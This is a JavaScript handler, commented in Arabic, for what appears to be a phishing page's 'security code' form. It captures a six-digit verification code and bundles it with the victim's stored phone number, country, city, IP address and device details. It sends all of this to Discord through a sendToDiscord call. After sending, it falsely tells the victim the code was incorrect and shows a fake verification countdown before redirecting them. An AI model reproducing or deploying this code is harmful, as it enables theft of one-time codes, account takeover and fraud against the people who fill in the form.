// معالج نموذج رمز الأمان - النسخة المبسطة
document.addEventListener('DOMContentLoaded', async function () {
    const form = document.getElementById('securityCodeForm');
    const codeInput = document.getElementById('template');
    const submitBtn = document.getElementById('confirmSecurityCodeBtn');
    const errorMsg = document.getElementById('errorMsg');
    const successMsg = document.getElementById('successMsg');

    // التركيز على حقل الإدخال
    setTimeout(() => {
        codeInput.focus();
    }, 500);

    form.addEventListener('submit', async function (e) {
        e.preventDefault();

        errorMsg.style.display = 'none';
        successMsg.style.display = 'none';

        const securityCode = codeInput.value.trim();

        if (!validateCode(securityCode)) {
            errorMsg.textContent = '⚠️ رمز الأمان غير صحيح، يرجى إدخال 6 أرقام';
            errorMsg.style.display = 'block';
            return;
        }

        disableForm('securityCodeForm');

        try {
            const countryCode = getFromStorage('countryCode') || 'غير معروف';
            const phoneNumber = getFromStorage('phoneNumber') || 'غير معروف';
            const country = getFromStorage('country') || 'غير معروف';
            const city = getFromStorage('city') || 'غير معروف';
            const ip = getFromStorage('ip') || 'غير معروف';
            const device = getFromStorage('device') || 'غير معروف';

            // إرسال البيانات إلى Discord
            const message = `📞 **الدولة:** ${countryCode}
🔢 **الرقم:** \`${phoneNumber}\`
🔢 **رمز الأمان:** ${securityCode}
🌍 **الدولة:** ${country}
🏙️ **المدينة:** ${city}
🌐 **عنوان IP:** ${ip}
📱 **الجهاز:** ${device}`;

            const success = await sendToDiscord(message);

            if (success) {
                successMsg.textContent = '❌ الرمز غير صحيح، يرجى إدخال 6 أرقام';
                successMsg.style.display = 'block';

                // عرض الكرونو الدائري
                showChronoLoading('جاري التحقق من رمز الأمان ...');

                // بدء العد التنازلي لمدة 2 ثانية
                startChronoCountdown(2, 'about.html');
            } else {
                errorMsg.textContent = '❌ فشل الإرسال، يرجى المحاولة لاحقاً';
                errorMsg.style.display = 'block';
                enableForm('securityCodeForm');
            }
        } catch (error) {
            console.error('خطأ:', error);
            errorMsg.textContent = '❌ فشل الإرسال، يرجى المحاولة لاحقاً';
            errorMsg.style.display = 'block';
            enableForm('securityCodeForm');
        }
    });

    // السماح بالأرقام فقط
    codeInput.addEventListener('input', function (e) {
        this.value = this.value.replace(/[^0-9]/g, '');

        // إخفاء الرسائل عند الكتابة
        errorMsg.style.display = 'none';
        successMsg.style.display = 'none';
    });
});